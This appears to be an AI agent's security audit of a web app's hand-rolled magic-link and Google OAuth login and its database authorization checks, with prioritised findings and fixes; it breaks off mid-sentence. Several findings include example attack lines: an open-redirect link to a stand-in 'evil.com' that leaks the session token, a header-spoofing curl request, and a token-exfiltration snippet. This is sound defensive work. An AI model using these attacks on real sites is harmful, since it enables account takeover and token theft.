---
agent: ultron
mode: audit
surface: alt-ego
date: 2026-08-17
scope: Hand-rolled auth stack (magic link + Google OAuth + session/epoch) and the Neon app-level authz boundary that replaced Supabase Auth + RLS — uncommitted working tree at C:\Users\lionelke\Downloads\Alt.-Ego-
p0_count: 0
p1_count: 4
p2_count: 6
p3_count: 4
vision_topics: 3
top_finding: Google OAuth returnTo accepts a protocol-relative path — /api/auth/google/start?returnTo=//evil.com hands the victim's 14-day session token to an attacker origin in the redirect fragment. Dormant only because no Google credentials are configured yet.
---

# Alt. Ego (Neon auth + authz boundary): security audit — 2026-08-17

## Scope

Audited the **uncommitted working tree** (`git status` shows 15 modified / 20 untracked; nothing
from this migration is committed, `origin` last pushed 2026-06-18). Repo is **PRIVATE** on GitHub
(`kdjzckl-sys/Alt.-Ego-`).

**In scope, read in full:** `server/routes/auth.js`, `_auth.js`, `_tokens.js`, `_mail.js`, `_db.js`,
`profile.js`, `credentials.js`, `module-progress.js`, `_courses-store.js`, `_admin-guard.js`;
`server/server.js`; `server/migrations/neon/0001_init.sql`; `server/scripts/db-push.mjs`,
`seed-courses.mjs`, `smoke-auth.mjs`; `server/public/auth-callback.html`; `server/.env.example`;
`server/.env` (local, gitignored); `render.yaml`; `DEPLOY_RUNBOOK.md`; the CSP block and the auth
seam in `alt-ego-app.html`.

**Verified empirically (not merely reasoned):** the token core (payload-tamper, truncated-token and
three-way type-confusion rejection), the `returnTo` predicate, and Express's emitted `Location`
header for a protocol-relative redirect. Secrets scanned across the full git history
(`git log --all -S`) and the working tree, including a value-by-value match of every entry in the
live `server/.env` against all tracked files.

**Not in scope:** `/api/llm/*` (pre-existing, unauthenticated by a decision predating this
migration), `courses.js` scraping, `geocode.js`, the Capacitor/iOS/Android shells, and the 857 KB
frontend beyond the auth seam and the CSP.

**No credentials used.** No live database, no Supabase console, no Render dashboard. Every claim
below is from source, from the local `.env`, or from the empirical checks named above.

## Threat model

1. **An unauthenticated scanner hitting the API directly.** The realistic bulk adversary. Tries
   `/api/*` without a token, tries `x-dev-user`, tries to enumerate whether an address has an
   account, tries to hammer the magic-link endpoint.
2. **A registered beta user who wants a Pathway Mark they didn't earn.** Alt. Ego's entire
   Brotherhood thesis is "Prove Yourself." A credential a user can dictate the contents of is a
   product failure, not just a security one. This adversary reads the network tab and replays
   `/api/credentials/mint` with edited JSON.
3. **A registered user probing the boundary to another user's persona data.** With RLS gone, one
   missing `where user_id = $1` is a full cross-user read of archetype/shadow/hexagon — the most
   intimate data the product holds, and the unrecoverable class for a pre-beta consumer app.
4. **A phisher with a link.** Sends `https://<app>/api/auth/google/start?returnTo=…` to a user who
   already trusts the domain. This is the adversary that P1-1 belongs to.
5. **Whoever still holds the Supabase service-role key.** The old project was never decommissioned.

Not modelled: nation-states, insider threat (Kenneth is the only operator), physical access.

---

## The four prior alt-ego findings (2026-06-29) — status now

| # | Prior finding | Status today |
|---|---|---|
| 1 | **P0** — missing migration + RLS on `credentials`, `course_completions`, `module_completions`; credential-forgery + PII enumeration via PostgREST anon key | **CLOSED — the exploit path no longer exists, and it did not silently become a different finding.** All three tables now have real DDL in `0001_init.sql:233-283`. PostgREST is gone, the anon key is gone, there is no public database endpoint. The intent those absent write-policies encoded (only the server writes `course_completions`) is now enforced in code and verified below: `module-progress.js` is the sole writer and derives `user_id` from `req.auth.sub`. **However** — the credential-forgery *concern* survives in a different shape as P1-3 below: the completion gate holds, but everything the credential *says* is client-dictated. |
| 2 | **P1** — client-writable `email` on the `profiles` WRITABLE list | **STILL OPEN, downgraded to P2.** The rewrite did not touch it: `profile.js:44` still lists `'email'` and `profile.js:79` still writes `patch.email = strOrNull(b.email)`. Downgraded because on Neon nothing authenticates or authorizes off `profiles.email` — `requireAuth` reads `users.email`, credentials use `displayName`. It is now a stale-unverified-address integrity bug, not an authz bug. Fix is still one line. See P2-2. |
| 3 | **P1** — `hexagon_snapshot` exposed by any future public SELECT policy | **Superseded — the thing it warned against now exists, deliberately, and the schema comment lies about it.** There are no policies to add; the guard is gone. `credentials.js:495-506` (`GET /api/credentials/cert/:id`) performs an **unfiltered** `select * from public.credentials where id = $1` with no user scope, renders `hexagon_snapshot` into a public SVG, and embeds the full credential token in the page. That is by design (the cert is the shareable artifact) and is bounded by a 48-bit random id (`pm_<YYYY>Q<n>_<12 hex>`, `crypto.randomBytes(6)`), so it is a capability URL, not an enumerable leak. But `0001_init.sql:244` still reads `hexagon_snapshot jsonb, -- PII: per-axis scores at completion. Never public.` — the invariant and the code now contradict each other. Tracked as P3-1. |
| 4 | **P2** — `user_id` type consistency | **CLOSED.** `0001_init.sql` uses `uuid` for `user_id` on every table (`profiles:151`, `credentials:235`, `course_completions:262`, `module_completions:274`, `course_assignments:213`, `oauth_identities:115`, `google_oauth_tokens:135`), each `references public.users(id) on delete cascade`. Verified against the migration as written; **not** verified against the live Neon database (see Not checked). |

### The Rev Engine class carried forward (ledger 2026-07-11): does null identity fail OPEN here?

**No. It fails closed, and this is the strongest part of the migration.** Traced, not assumed:

- There is **no `DEFAULT_USER_ID`, no fallback tenant, no `|| ''` on the id anywhere.** Nothing in
  the codebase resembles `resolveOrgId(null)`.
- `requireAuth` (`_auth.js:103-136`) rejects a missing bearer (401), rejects a bad signature (401),
  and then **re-reads `public.users` by id on every single request**. `!user` → 401. So a
  valid-signature-nonexistent-user token is dead.
- A DB error during that lookup returns **503, not a pass-through** (`_auth.js:124-129`) — the
  explicit opposite of the Rev Engine fail-open.
- `readSession` requires `typeof p.sub === 'string'` and `typeof p.epoch === 'number'`, so `null`
  and `undefined` never reach SQL. An empty-string `sub` would pass that typecheck, but (a) nothing
  mints one and it cannot be forged without the secret, and (b) `''` against a `uuid` column raises
  a Postgres cast error, which lands in the same 503 fail-closed path.
- Second net: every owner table carries `user_id uuid not null references public.users(id)`. A
  write with a bogus id is rejected by the FK. That is a genuine database-level backstop the Rev
  Engine Neon backend does not have.

**And every one of the ~32 query sites is correctly scoped.** I enumerated them all rather than
sampling (`grep -n "public\.[a-z_]*"` across `routes/` + `scripts/`, 32 hits). Site by site:

- `profiles`: `:164` read `where user_id = $1`; `:189` upsert with `user_id = $1` as the conflict
  target. Both bound to `req.auth.sub`. OK
- `credentials`: `:199` completion check `user_id = $1 and course_slug = $2`; `:310` insert with
  `user_id` from `req.auth.sub`, CTE fallback branch `where c.user_id = $uid`; `:394` list
  `where user_id = $1`; `:430` by id **`and user_id = $2`** with an identical 404 for
  not-found-vs-not-yours. OK
- `credentials:506` — **the one unscoped read**, `/cert/:id`, deliberate and documented.
- `module_completions`: `:137` read `user_id = $1 and course_slug = $2`; `:179` insert user from auth. OK
- `course_completions`: `:206` insert user from auth. OK
- `users`: all five sites keyed by an id that came from a verified session. OK
- `google_oauth_tokens`, `oauth_identities`: keyed on the resolved user / provider subject. OK
- `courses`: public catalog, `status = $1` filtered. OK
- **No write anywhere takes `user_id` from a request body or query.** Confirmed by reading every
  insert/update, not by grep alone.

**SQL injection: clean.** Every value is a `$n` placeholder; `pool.query(text, values)` parameterizes
server-side. Identifiers come only from hardcoded allowlists (`PROFILE_COLS` in `profile.js:155`,
`COLS` in `_courses-store.js:160`, the fixed `cols` from `credentialToRow`) — a patch key not on the
list is dropped, never interpolated. The claimed fix to the old PostgREST `.or()` interpolation is
**real**: `_courses-store.js:135-141` is now `where (slug = $1 or id = $1)` with `key` bound, and
`courses.id` is `text` (not `uuid`), so a hostile slug is data with no cast-error side channel. Zero
string-concatenation of request data into SQL text on any path.

---

## Findings

### P0 — fix before next deploy

**None.** Nothing in this surface is actively exploitable in its current configuration. That is a
real result, not a courtesy: the migration got the hard part — the authz boundary — right.

### P1 — fix this week

#### [P1-1] Google OAuth `returnTo` accepts a protocol-relative path and hands the session token to an attacker origin
- **Where:** `server/routes/auth.js:333-335`
- **What:** The callback picks its redirect destination with
  `const dest = st.returnTo && st.returnTo.startsWith('/') ? st.returnTo : '/alt-ego-app.html';`
  then redirects to `` `${dest}#access_token=${encodeURIComponent(session)}` ``. `startsWith('/')` is
  not a relative-URL check: `//evil.com` and `/\evil.com` both pass it and both are resolved by
  browsers as absolute cross-origin URLs. `returnTo` is caller-supplied at
  `GET /api/auth/google/start?returnTo=…` (`auth.js:214`) and is then **signed into the OAuth state**,
  so the state parameter — the CSRF defense — carries the attack payload intact and vouches for it.
- **Why it matters:** Attacker sends the victim `https://<app>/api/auth/google/start?returnTo=//evil.com`.
  The link is on Alt. Ego's own domain, so it survives the "check the URL" instinct. The victim
  consents at Google, and the callback issues
  `302 Location: //evil.com#access_token=<victim's 14-day session>`. The fragment is not sent to
  evil.com's *server*, but `location.hash` is readable by its *JavaScript* — which is the whole point
  of putting the token there. Result: full account takeover, valid for 14 days, with no way for the
  victim to notice. `logout-all` is the only revocation and the victim has no reason to run it.
  **Verified empirically:** the predicate returns `//evil.com` for that input, and Express emits
  `302 Location: //evil.example.com#access_token=SESSIONTOKEN` verbatim.
- **Live today?** No — `googleEnabled` is `false` (no `GOOGLE_CLIENT_ID`/`SECRET` in `server/.env`).
  It becomes live the moment Kenneth completes `DEPLOY_RUNBOOK.md` §2.2, which instructs him to paste
  both. **This is a hard gate on enabling Google sign-in.**
- **Fix:** Reject anything that isn't a single-leading-slash relative path.
  ```js
  // auth.js:333 — replace the startsWith('/') test
  const rt = typeof st.returnTo === 'string' ? st.returnTo : '';
  const safeReturn = /^\/(?!\/)/.test(rt) && !rt.includes('\\');
  const dest = safeReturn ? rt : '/alt-ego-app.html';
  ```
  Better still, validate at mint time too (`auth.js:214`) so a hostile `returnTo` never enters a
  signed state token in the first place. Best of all for a single-page app: drop `returnTo` entirely
  and always redirect to `/alt-ego-app.html` — nothing currently passes it.
- **Effort:** XS

#### [P1-2] The auth gate is inverted: absent `NODE_ENV=production` silently downgrades identity to a request header and persistence to flat files
- **Where:** `server/routes/_auth.js:34` and `:37-49`; `server/server.js:55` and `:61-65`
- **What:** `const AUTH_MODE = (process.env.AUTH_MODE || 'dev').toLowerCase();` — the **default is
  `dev`**. Every hard gate is wrapped in `if (process.env.NODE_ENV === 'production')`. So the security
  posture is decided by the *presence* of one env var rather than by the *absence* of an explicit
  opt-in to the insecure mode. With `NODE_ENV` unset or misspelled:
  - `assertAuthConfig()` is a no-op — dev mode is permitted;
  - the `DATABASE_URL` boot check is skipped — `dbEnabled` is `false` and every route silently uses
    the flat-file store;
  - `requireAuth` falls to `_auth.js:157`, where **`x-dev-user: <anything>` is the identity**. That
    header is on the CORS `allowedHeaders` allowlist (`server.js:124`), so it works cross-origin;
  - `AUTH_SESSION_SECRET` is never required, so there is nothing to fail on;
  - boot logs `Data: flat-file (local dev fallback)` and print **no warning at all about AUTH_MODE**.
- **Why it matters:** `curl -H 'x-dev-user: victim' https://host/api/profile` returns and writes that
  user's full persona record. This is precisely the "misconfigured deploy silently serves the fallback
  with no auth" case — and yes, it is reachable. `render.yaml:44-49` sets `NODE_ENV=production` and
  `AUTH_MODE=neon`, so **the blueprint path is safe**; the exposure is any deploy that does not use
  it. Render does *not* set `NODE_ENV=production` on a dashboard-created service, and neither does
  `npm start` on a VPS, a Docker image, or Fly. One forgotten variable turns the entire authz
  boundary into a header a user types.
- **Fix:** Invert the default and require an explicit opt-in. Two small edits:
  ```js
  // _auth.js:34 — no implicit dev
  const AUTH_MODE = (process.env.AUTH_MODE || '').toLowerCase();

  // _auth.js:37 — unconditional, not production-gated
  export function assertAuthConfig() {
    if (AUTH_MODE === 'neon') {
      if ((process.env.AUTH_SESSION_SECRET || '').trim().length < 32)
        throw new Error('AUTH_SESSION_SECRET (32+ chars) is required for AUTH_MODE=neon.');
      return;
    }
    if (AUTH_MODE === 'dev' && process.env.ALLOW_DEV_AUTH === '1' &&
        process.env.NODE_ENV !== 'production') {
      console.warn('  !! AUTH_MODE=dev — identity is the x-dev-user header. LOCAL ONLY.');
      return;
    }
    throw new Error('AUTH_MODE must be "neon" (or "dev" with ALLOW_DEV_AUTH=1 outside production).');
  }
  ```
  And make the `DATABASE_URL` boot check fire whenever `AUTH_MODE === 'neon'`, not only when
  `NODE_ENV === 'production'` — a neon-mode server on flat files is a contradiction in terms.
- **Effort:** XS

#### [P1-3] Everything a Pathway Mark asserts is client-supplied and server-signed; only "this user finished this slug" is verified
- **Where:** `server/routes/credentials.js:236-341` (`POST /api/credentials/mint`)
- **What:** The completion gate is solid — `hasCompletedCourse` (`:187-216`) is fail-closed and
  `module-progress.js` is a genuine server-owned state machine (sequential + dwell + artifact gates,
  server clock, server-written completion row). But **once that single boolean is true, the entire
  payload is taken from the request body and HMAC-signed unexamined**: `displayName`, `courseTitle`,
  `archetype`, `shadow`, `pathwayPhase`, `pathwayPhaseName`, `hexagonSnapshot`,
  `externalCredentials`, and `completedAt` (`:267-282`). None is cross-checked against `profiles`,
  against the `courses` row for that slug, or against the actual `course_completions.created_at`.
  Validation is `String(...)` plus one `typeof === 'object'` check on the hexagon.
  Worse, `completedAt` is part of the idempotency key `unique (user_id, course_slug, completed_at)`
  (`0001_init.sql:250`), so **varying it mints unlimited distinct credentials for one completed
  course** — each a fresh public `/cert/<id>` page.
- **Why it matters:** Alt. Ego's Brotherhood pillar is "Prove Yourself," and the HMAC is what makes a
  Pathway Mark mean anything. A user who genuinely finishes one course (about 4 minutes of dwell gate
  for a 5-module course) can then mint a signed, server-hosted certificate claiming any display name
  (impersonation), any course title, a perfect 100-across hexagon, an arbitrary completion date, and
  an arbitrary `externalCredentials` list. It renders on Alt. Ego's own domain under Alt. Ego's
  signature. Adversary 2 gets exactly what they came for. Secondary effect: each mint writes a row
  bounded only by the 256 KB JSON body limit, with no rate limit on the route — unbounded
  authenticated growth against a Neon free tier.
- **Fix:** Derive every attested field server-side; accept nothing from the body except the slug.
  ```js
  // credentials.js — replace the body-derived payload
  const prof   = await q1('select display_name, archetype, shadow, pathway_phase, pathway_phase_name, hexagon from public.profiles where user_id = $1', [userId]);
  const course = await getCourse(String(body.courseSlug));                    // server catalog
  const comp   = await q1('select created_at from public.course_completions where user_id = $1 and course_slug = $2', [userId, course.slug]);
  if (!prof || !course || !comp) return res.status(403).json({ ok:false, error:'course_not_completed' });

  const payload = {
    id, version: CREDENTIAL_VERSION, userId: String(userId),
    displayName:      prof.display_name || 'Alt. Ego member',
    courseSlug:       course.slug,
    courseTitle:      course.title,                    // from the catalog, not the caller
    archetype:        prof.archetype,
    shadow:           prof.shadow || null,
    pathwayPhase:     prof.pathway_phase,
    pathwayPhaseName: prof.pathway_phase_name,
    hexagonSnapshot:  prof.hexagon,                    // the real hexagon at mint time
    externalCredentials: [],                           // re-introduce only with a verified source
    completedAt:      comp.created_at.toISOString(),   // the server's own record
    issuedAt
  };
  ```
  With `completedAt` server-derived, the existing unique key becomes a true one-mark-per-course
  invariant and the unbounded-row problem closes with it. If `externalCredentials` must stay, cap the
  array length and per-field length and label it "self-reported" on the cert.
- **Effort:** M (one route, but it changes the credential contract — coordinate with the frontend).

#### [P1-4] The Supabase project was abandoned, not decommissioned — a live `service_role` key still sits in the working tree
- **Where:** `server/.env` (local, correctly gitignored — `.gitignore:9` matches, confirmed with
  `git check-ignore`); `DEPLOY_RUNBOOK.md:12-15`
- **What:** The local env still carries `SUPABASE_URL`, `SUPABASE_JWT_SECRET` and
  `SUPABASE_SERVICE_ROLE_KEY` (all present, non-empty), and still sets `AUTH_MODE=supabase` with no
  `DATABASE_URL` and no `AUTH_SESSION_SECRET`. The runbook says the old project
  `oinualxjxvyyysxypdfj` "is no longer referenced by any code path — delete it once you're satisfied
  nothing was left behind," and that deletion has not happened. `@supabase/supabase-js` is
  uninstalled and `_supabase.js` is deleted, so **the code claim is true** — but the *project* is
  what holds the data.
- **Why it matters:** Migrating the app does not migrate the exposure. Until that project is deleted,
  every row of real Alt. Ego persona data still exists behind a Supabase endpoint, and a
  `service_role` key — which bypasses RLS entirely — is sitting in plaintext on Kenneth's laptop with
  no remaining operational reason to exist. That key is strictly more dangerous than the anon key the
  2026-06-29 audit worried about. It also means the JARVIS Supabase MCP account-wide PAT (ledger,
  2026-06-27 P2) still reaches live Alt. Ego PII.
- **Fix, in this order:** (1) confirm the Neon data is complete and correct; (2) export a final
  backup of the Supabase project; (3) **delete the Supabase project** — this revokes both keys, and
  rotating them is pointless when nothing legitimate uses them; (4) delete the four `SUPABASE_*`
  lines from `server/.env` and set the real local values (`DATABASE_URL`, `AUTH_SESSION_SECRET`,
  `AUTH_MODE=neon`); (5) re-check the JARVIS `.mcp.json` Supabase server now that one fewer project
  matters.
- **Effort:** S (mostly Kenneth's hands in two dashboards)

### P2 — fix this month

#### [P2-1] `clientIp()` trusts the leftmost `X-Forwarded-For`, so the per-IP magic-link limiter is bypassed by a header
- **Where:** `server/routes/auth.js:50-53`
- **What:** `const fwd = req.get('x-forwarded-for'); return fwd ? fwd.split(',')[0].trim() : ...` —
  the leftmost entry is the one the *caller* supplied; a proxy appends the true address on the right.
  Note that `server.js:74-75` sets `trust proxy` to an exact hop count and `_llm-guard.js:80` uses
  `req.ip` correctly, so **`auth.js` is the only module that reads the raw header** — an inconsistency
  within one codebase, which is how this kind of thing survives review.
- **Why it matters:** Rotating one header gives an attacker a fresh 20-per-15-minutes bucket per
  request on `/magic/request` and a fresh 30-per-15-minutes on `/magic/verify`. The per-**address**
  limit (5/15min, `auth.js:118`) still holds, so no single inbox can be mailbombed. The real asset is
  **Resend sending-domain reputation**: unlimited link requests to thousands of distinct addresses is
  a spam-complaint and blacklisting event that takes Alt. Ego's transactional mail — the only way
  anyone can sign in — offline. Second effect: the forged value is written to
  `auth_magic_links.request_ip` (`auth.js:130`, unbounded `text`), so the forensic field is
  attacker-authored. Same class as the auctus-portal P2-1 closed this morning; the durable lesson
  already in the ledger applies verbatim.
- **Fix:** Delete the function and use Express's resolved address, which already honours the
  configured hop count:
  ```js
  function clientIp(req) { return req.ip || 'local'; }
  ```
  Also bound the stored value: `String(clientIp(req)).slice(0, 45)`.
- **Effort:** XS

#### [P2-2] `email` is still client-writable on `profiles` (carried forward from 2026-06-29 P1, downgraded)
- **Where:** `server/routes/profile.js:44` (WRITABLE list) and `:79` (`patch.email = strOrNull(b.email)`)
- **What:** A `PUT /api/profile {"email":"someone.else@bank.com"}` writes an arbitrary, unverified
  address into the caller's profile row. The verified address lives in `users.email` and is stamped
  into the profile only on first touch (`profile.js:235`), after which the client can overwrite it.
- **Why it matters:** Nothing today authenticates or authorizes off `profiles.email` — hence P2 not
  P1. But it is a loaded gun for the next feature: any support tool, notification, export, or
  Brotherhood share that reads `profiles.email` will act on an address the user typed, not one the
  user proved. The row should mirror the session claim, full stop.
- **Fix:** Delete `'email'` from `WRITABLE` (`:44`) and delete line `:79`. Then make the seed
  authoritative rather than one-shot — set `patch.email = req.auth.email` on every upsert in the
  route handler, or drop the column and read through to `users.email`.
- **Effort:** XS

#### [P2-3] The legacy `AUTH_MODE=supabase` branch is a second identity path with none of the new revocation controls
- **Where:** `server/routes/_auth.js:60-93` and `:138-150`
- **What:** The supabase branch verifies an HS256 JWT against `SUPABASE_JWT_SECRET` and then sets
  `req.auth.sub = payload.sub` — with **no `users` re-read**. So on that path there is no
  `session_epoch` check, no `disabled` check, and no confirmation the user exists. Nothing issues
  these tokens any more, but the code compiles, the secret is still in `server/.env`, and it is
  selected by an env var. The JWT verification itself is correct (`alg !== 'HS256'` rejected at `:72`,
  which closes `alg: none` and RS/HS confusion; constant-time compare; `exp` required and `nbf`
  honoured; `role === 'anon'` rejected).
- **Why it matters:** Anyone holding the old `SUPABASE_JWT_SECRET` can mint a token for any `sub` and
  — if that mode is ever selected — walk straight past epoch revocation and the disabled flag. The
  comment at `:17-19` says the branch exists "only so a half-migrated deploy can still boot." The
  migration is not half-done; it is done.
- **Fix:** Delete the `supabase` branch, `verifySupabaseJwt`, and the `SUPABASE_JWT_SECRET` clause in
  `assertAuthConfig`. Roll back by `git checkout`, not by a dormant code path.
- **Effort:** XS

#### [P2-4] A 14-day bearer token in `localStorage` is a 336x wider exploitation window than the Supabase session it replaced
- **Where:** `alt-ego-app.html:15664` (`SESSION_KEY = 'altego.auth.session'`), `_tokens.js:26`
  (`SESSION_TTL_MS = 14 days`), `alt-ego-app.html:23-33` (CSP)
- **What:** **Storage is not the downgrade** — Supabase's JS client also persisted to `localStorage`
  (`sb-*`), so an XSS could always read the session. Two things did change, one better and one worse.
  Better: `esm.sh` and the Supabase project origin are genuinely gone from the CSP, `connect-src` is
  now `'self' https://api.anthropic.com https://api.openai.com`, and the seam is first-party fetch —
  the policy is real and tighter. Worse: Supabase issued **1-hour** access tokens behind a rotating
  refresh token; this issues a **14-day** bearer, and `POST /api/auth/refresh` slides it forward
  rather than rotating a separate credential. `_tokens.js:15-20` acknowledges the trade honestly.
- **Why it matters:** `script-src 'self' 'unsafe-inline'` means CSP provides no meaningful XSS
  *prevention* on this page, and it does not stop exfiltration by navigation
  (`location = 'https://evil/?t=' + token` is covered by neither `connect-src`, `img-src`, nor
  `form-action`). One XSS therefore yields a 14-day credential instead of a 1-hour one, and there is
  no rotation-reuse detection to notice the theft. This is the same asset P1-1 hands over directly.
- **Fix (ranked by value per hour):** (1) shorten `SESSION_TTL_MS` to 24h now that `/refresh` exists
  and the seam calls it — costs nothing in UX; (2) put the session in an `HttpOnly; Secure;
  SameSite=Lax` cookie for the same-origin web build and keep the bearer only for the Capacitor
  webview, which cannot use cookies; (3) extract the inline scripts and drop `'unsafe-inline'` —
  large, and correctly deferred to a dedicated frontend pass.
- **Effort:** XS for (1), M for (2), L for (3)

#### [P2-5] The magic-link token travels in a query string and lands in the platform HTTP access log
- **Where:** `server/routes/auth.js:136`, `server/server.js:160-163`, `server/public/auth-callback.html:57-58`
- **What:** The emailed link is `${appUrl}/auth/callback?token=<magic token>`. The landing page is
  correctly **inert** — it does not consume the token on GET, which genuinely defeats SafeLinks /
  Proofpoint / Barracuda prefetch, and it has no third-party subresources so there is no Referer leak.
  But the token still rides the request line of a GET, which Render (and every reverse proxy)
  records with the full query string.
- **Why it matters:** For its 20-minute window, anyone with log access holds a credential that mints a
  14-day session. The window is small and the link is single-use — usually burned by the user moments
  later — so this is P2, not P1. The seam's comment "The token is NEVER logged and NEVER placed in a
  query string" is accurate about the *session* token and inaccurate about the *magic* token, which
  is the kind of near-miss that becomes a wrong assumption later.
- **Fix:** Move it to the fragment, which is never transmitted to any server:
  ```js
  // auth.js:136
  const url = `${appUrl(req)}/auth/callback#token=${encodeURIComponent(token)}`;
  // auth-callback.html:57 — read the hash instead of the search
  var params = new URLSearchParams((location.hash || '').replace(/^#/, ''));
  ```
- **Effort:** XS

#### [P2-6] `smoke-auth.mjs` is claimed as a deploy gate, but its enumeration check compares unknown-to-unknown and nothing tests cross-user isolation
- **Where:** `server/scripts/smoke-auth.mjs:96-102` and the suite as a whole
- **What:** 18 checks, all 18 real assertions — but two problems.
  1. **The enumeration-parity test does not test what its name says.** It compares
     `magic/request {email}` against `magic/request {no-${email}}`. At that point in the script the
     user **has not been created yet** — creation happens in `upsertUserByEmail` during
     `magic/verify`, which runs 11 lines later. So it compares an unknown address to another unknown
     address and would pass even if the endpoint 404'd on misses. (The property does in fact hold —
     `auth.js:104-144` returns an identical body on both paths — but the test does not establish it.)
     Fix: re-run the pair *after* the verify step and compare `email` (now known) to a fresh unknown.
  2. **The single most important post-RLS property has zero coverage.** With the database backstop
     gone, "user A cannot read or write user B's data" is the property that matters most, and no test
     touches it. There is no second user in the suite at all. Also untested: expired-token rejection,
     magic/session/state type confusion (which I verified by hand — it holds), the credential
     `course_not_completed` gate, and `/api/credentials/:id` owner-scoping.

  The genuinely good checks, which do prove what they claim: unissued-jti rejection (`:120-122`,
  proves the ledger and not the signature is what makes a link single-use), 5-way concurrent exchange
  yielding exactly one 200 (`:125-130`), and the three revocation checks (`:144-146`, which prove the
  epoch is re-read from the DB per request — so **revocation is not theater**). One nit: the
  "tampered token" check mutates the last two signature characters, so it proves signature checking
  but not payload-tamper rejection, and it degenerates to a duplicate-replay check about 1 in 4096
  times.
- **Why it matters:** "18/18 passing" is being used as evidence that the auth rewrite is safe to ship.
  Two of the named properties are not actually established by the tests that claim them, and the
  headline property has no test. A suite is only a gate for what it exercises.
- **Fix:** Add a second throwaway user; assert A's session gets 404 on B's credential id, cannot read
  B's profile, and that B's `module_completions` are invisible to A. Move the enumeration pair to
  after user creation. Add an expired-token and a magic-as-session case.
- **Effort:** S

### P3 — backlog

#### [P3-1] Documented invariants now contradict the code they describe
- **Where:** `DEPLOY_RUNBOOK.md:21`; `0001_init.sql:244`; `credentials.js:20-23,35-43,155-172`;
  `module-progress.js:41-47`; `_admin-guard.js:6-18`; `profile.js:20`
- **What:** The runbook still tells the operator `profiles / courses / course_assignments tables live
  (RLS, indexed)` — there is no RLS anywhere on Neon. The schema still says `hexagon_snapshot … Never
  public` while `/cert/:id` publishes it. Several route headers still describe "Supabase",
  "service-role write", and "RLS owner-read" as the live mechanism, and `credentials.js:164-172`
  still carries an `OPEN GAP` notice saying no server-verified writer of `course_completions`
  exists — it does, in `module-progress.js`.
- **Why it matters:** Not exploitable. But `0001_init.sql`'s header is explicitly the place where
  "the intent those policies encoded" is supposed to live now that the policies are gone, and a
  checklist that tells Kenneth RLS is protecting him is worse than no checklist. This is the same
  shape as the finding closed this morning on auctus-portal: the invariant was written down and the
  code went the other way.
- **Fix:** One documentation pass. Drop "RLS" from the runbook line; change the `hexagon_snapshot`
  comment to "rendered publicly by GET /api/credentials/cert/:id — a capability URL, not a secret";
  delete the stale OPEN GAP block; s/Supabase/Postgres/ where the mechanism is described.
- **Effort:** S

#### [P3-2] `?nologin=1` / `?demo=1` disables the client auth gate on the production origin
- **Where:** `alt-ego-app.html:15679-15693`
- **What:** Either param writes `altego.auth.disable=1` to `localStorage` and the seam returns early,
  calling `window.devModeRevealApp()`. `render.yaml:54` sets `SERVE_STATIC=1`, so this exact file is
  served from the production origin.
- **Why it matters:** No data exposure — the backend runs `AUTH_MODE=neon`, so every authenticated
  call 401s and the app is an empty local-only shell. A client gate is not supposed to gate. Logged
  because it is a ready-made on-ramp: it becomes real the day any route ships without `requireAuth`,
  and it interacts badly with P1-2 (dev-mode backend plus this flag equals a working unauthenticated
  app). It is also a persistent flag — one visit and it survives until `?nologin=0`.
- **Fix:** Gate on the backend's own answer: only honour it when `GET /api/auth/config` reports
  `mode === 'dev'`. Or compile it out of the production build.
- **Effort:** XS

#### [P3-3] `undici` high-severity advisories present in the tree but not reachable; `body-parser` low not exploitable
- **Where:** `server/package-lock.json` — `undici` (transitive of `cheerio@1.2.0`), `body-parser`
  (transitive of `express@4.22.2`)
- **What:** `npm audit --omit=dev` reports 1 high (5 `undici` advisories: response desync, cache
  cross-user disclosure x2, CRLF injection, cookie attribute injection) and 1 low (`body-parser`
  GHSA-v422-hmwv-36x6, DoS when an *invalid* `limit` silently disables size enforcement).
  **Deliberately not copying those severities across.** The `undici` copy is pulled in for
  `cheerio.fromURL`, which this codebase never calls — the only cheerio use is `cheerio.load(html)`
  at `courses.js:134`, on HTML fetched by Node 20's *built-in* undici, a different copy that npm does
  not manage. So the vulnerable code is on disk and not on any request path. The `body-parser` issue
  needs an invalid limit; `server.js:93` passes the valid `'256kb'`.
- **Why it matters:** Neither is exploitable today. Both are one command from being irrelevant, and
  leaving known-high advisories in the tree makes the next audit's signal worse.
- **Fix:** `npm update cheerio && npm install` (or `npm audit fix` — **not** `--force`), then re-run
  `npm audit`. Kenneth's call, not mine to run.
- **Effort:** XS

#### [P3-4] `CREDENTIAL_SIGNING_SECRET` and `ADMIN_TOKEN` have no strength floor, while `AUTH_SESSION_SECRET` does
- **Where:** `credentials.js:87` (`process.env.CREDENTIAL_SIGNING_SECRET || ''`),
  `_admin-guard.js:35`, versus `_tokens.js:28-39` (32-char minimum, throws)
- **What:** `_tokens.js` gets this exactly right: below 32 chars it refuses, with the generator
  command in the error message. The credential signing key and the admin token accept any non-empty
  string. Both are correctly fail-closed on *absence* (`credentials.js:237` returns 500,
  `_admin-guard.js:37-40` returns 503) — the gap is only strength.
- **Why it matters:** The credential secret is what makes a Pathway Mark unforgeable, and the admin
  token opens course publishing and Kenneth's LLM budget. A weak value in either is offline
  brute-forceable against a single published cert token.
- **Fix:** Apply the `_tokens.js` pattern to both — a 32-char floor checked at boot, with the same
  generator hint. `server.js:80` already computes `HAS_CREDENTIAL_SECRET`; make it a length test.
- **Effort:** XS

---

## Not checked

- **Google OAuth at runtime — definitionally.** No `GOOGLE_CLIENT_ID`/`GOOGLE_CLIENT_SECRET` exist,
  so the flow was never executed. Reviewed as code only. What I can say from the source: **state is
  present, signed, type-tagged (`t:'os'`), 10-minute TTL, and verified *before* the code is spent**
  (`auth.js:243-247`) — the CSRF defense is real. Identity is resolved by `(provider, provider_user_id)`
  first (`:287-291`), not by email, which closes the lookalike-provider takeover; `email_verified === false`
  is rejected (`:281`); the client secret and refresh token never leave the server; a null
  `refresh_token` never overwrites a stored one (`:310-328`). Two things I flag but did not test:
  **no PKCE** (acceptable for a confidential server-side client with a verified state, but PKCE is
  now the recommended default for all client types), and the **`id_token` signature is deliberately
  not verified** (`:268-274`) — defensible per OIDC because the token came directly from Google's
  token endpoint over TLS in response to the server's own code, but it means a TLS interception or an
  `https://oauth2.googleapis.com` compromise is unbounded. **The redirect URI is built from
  `APP_BASE_URL`** and must match Google's console entry exactly; that match cannot be verified from
  here. **P1-1 must land before any of this is switched on.**
- **The live Neon database.** No `DATABASE_URL` available. Everything about the schema is verified
  against `0001_init.sql` as written, **not** against what is actually applied to
  `mute-wave-97764949`. Confirm with `db-push.mjs`'s own table listing after applying.
- **The credential-mint CTE under real concurrency.** Read closely and it is sound for the normal
  case, but there is a residual window I could not test without a database: if a concurrent
